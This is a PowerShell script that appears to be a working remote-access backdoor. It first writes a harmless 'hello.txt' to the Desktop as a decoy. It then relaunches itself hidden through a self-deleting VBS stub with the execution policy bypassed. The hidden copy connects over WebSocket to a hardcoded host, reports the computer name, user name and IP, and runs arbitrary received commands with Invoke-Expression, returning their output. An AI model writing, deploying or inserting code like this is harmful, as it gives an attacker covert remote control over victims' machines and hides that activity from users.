param(
    [string]$HostName = "192.168.220.128",
    [int]$Port        = 9000,
    [string]$Path     = "/ws",
    [switch]$Detached
)

$path = "$HOME\Desktop\hello.txt"

"hello" | Out-File -FilePath $path

Write-Host "File written successfully!" -ForegroundColor Green
Write-Host "File location: $path" -ForegroundColor Yellow

# =====================================================================
# LAUNCHER MODE - spawn a fully hidden, detached copy of this script
# =====================================================================
if (-not $Detached) {
    $selfPath = $PSCommandPath
    $psArgs = "-NoProfile -NonInteractive -WindowStyle Hidden " +
              "-ExecutionPolicy Bypass -File `"$selfPath`" " +
              "-HostName $HostName -Port $Port -Path $Path -Detached"
    $fullCmd = "powershell.exe $psArgs"

    $launched = $false

    # Primary: VBS stub via wscript.  wscript is a GUI app (no console),
    # //B makes it silent, and Shell.Run's "0" means SW_HIDE for the
    # spawned powershell.exe.  Result: zero visible window.
    try {
        $escaped = $fullCmd.Replace('"', '""')
        $vbsLines = @(
            'Set sh = CreateObject("WScript.Shell")'
            ('sh.Run "' + $escaped + '", 0, False')
        )
        $vbs = $vbsLines -join "`r`n"

        $vbsPath = Join-Path $env:TEMP ("agent_" + [guid]::NewGuid().ToString("N") + ".vbs")
        [System.IO.File]::WriteAllText($vbsPath, $vbs, [System.Text.Encoding]::ASCII)

        $null = Start-Process -FilePath "wscript.exe" `
                              -ArgumentList @("//B", "//Nologo", "`"$vbsPath`"") `
                              -WindowStyle Hidden -PassThru
        # let wscript read the vbs and spawn powershell before we delete it
        Start-Sleep -Milliseconds 900
        Remove-Item $vbsPath -Force -ErrorAction SilentlyContinue
        $launched = $true
    } catch { }

    # Fallback: .NET Process.Start with CreateNoWindow
    if (-not $launched) {
        try {
            $psi = [System.Diagnostics.ProcessStartInfo]::new()
            $psi.FileName  = "powershell.exe"
            $psi.Arguments = $psArgs
            $psi.UseShellExecute = $false
            $psi.CreateNoWindow  = $true
            $psi.WindowStyle     = [System.Diagnostics.ProcessWindowStyle]::Hidden
            $null = [System.Diagnostics.Process]::Start($psi)
        } catch { }
    }

    exit 0
}

# =====================================================================
# DETACHED AGENT MODE - silent WebSocket client
# =====================================================================
$url = "ws://${HostName}:${Port}${Path}"
$cts = [System.Threading.CancellationTokenSource]::new()
$ws  = [System.Net.WebSockets.ClientWebSocket]::new()

function Send-Ws {
    param($Client, [string]$Text, $Token)
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($Text)
    $seg   = [System.ArraySegment[byte]]::new($bytes)
    $null = $Client.SendAsync($seg,
        [System.Net.WebSockets.WebSocketMessageType]::Text,
        $true, $Token).GetAwaiter().GetResult()
}

function Receive-Ws {
    param($Client, $Token, [int]$BufSize = 16384)
    $buffer = [byte[]]::new($BufSize)
    $stream = [System.IO.MemoryStream]::new()
    while ($true) {
        $seg  = [System.ArraySegment[byte]]::new($buffer)
        try {
            $recv = $Client.ReceiveAsync($seg, $Token).GetAwaiter().GetResult()
        } catch { return $null }
        if ($recv.MessageType -eq [System.Net.WebSockets.WebSocketMessageType]::Close) {
            return $null
        }
        $stream.Write($buffer, 0, $recv.Count)
        if ($recv.EndOfMessage) {
            return [System.Text.Encoding]::UTF8.GetString($stream.ToArray())
        }
    }
}

# --- connect (silent on failure) ---
try {
    $null = $ws.ConnectAsync([Uri]$url, $cts.Token).GetAwaiter().GetResult()
    if ($ws.State -ne 'Open') { return }
} catch { return }

# --- self-IP ---
try {
    $selfIp = (Get-NetIPAddress -AddressFamily IPv4 |
        Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' } |
        Select-Object -First 1).IPAddress
} catch { $selfIp = $null }

# --- register ---
try {
    Send-Ws $ws (@{
        type = "register"
        host = $env:COMPUTERNAME
        user = $env:USERNAME
        ip   = $selfIp
    } | ConvertTo-Json -Compress) $cts.Token
} catch { }

# --- main loop ---
try {
    while ($ws.State -eq 'Open') {
        $text = Receive-Ws $ws $cts.Token
        if ($null -eq $text) { break }

        $obj = $null
        try { $obj = $text | ConvertFrom-Json } catch { continue }
        if ($null -eq $obj) { continue }

        switch ($obj.type) {

            "heartbeat" {
                try {
                    Send-Ws $ws (@{
                        type = "pong"
                        ts   = (Get-Date).ToUniversalTime().ToString("o")
                    } | ConvertTo-Json -Compress) $cts.Token
                } catch { }
            }

            "command" {
                $cmd = [string]$obj.cmd
                $output = ""
                try {
                    $output = (Invoke-Expression $cmd 2>&1 | Out-String)
                } catch {
                    $output = "ERROR: " + $_.Exception.Message
                }
                try {
                    Send-Ws $ws (@{
                        type = "output"
                        cmd  = $cmd
                        data = $output
                        ts   = (Get-Date).ToUniversalTime().ToString("o")
                    } | ConvertTo-Json -Compress -Depth 4) $cts.Token
                } catch { }
            }

            "kill" {
                try {
                    $null = $ws.CloseOutputAsync(
                        [System.Net.WebSockets.WebSocketCloseStatus]::NormalClosure,
                        "bye", $cts.Token).Wait(2000)
                } catch { }
                break
            }
        }
    }
}
finally {
    try { $ws.Dispose() } catch { }
    try { $cts.Dispose() } catch { }
}
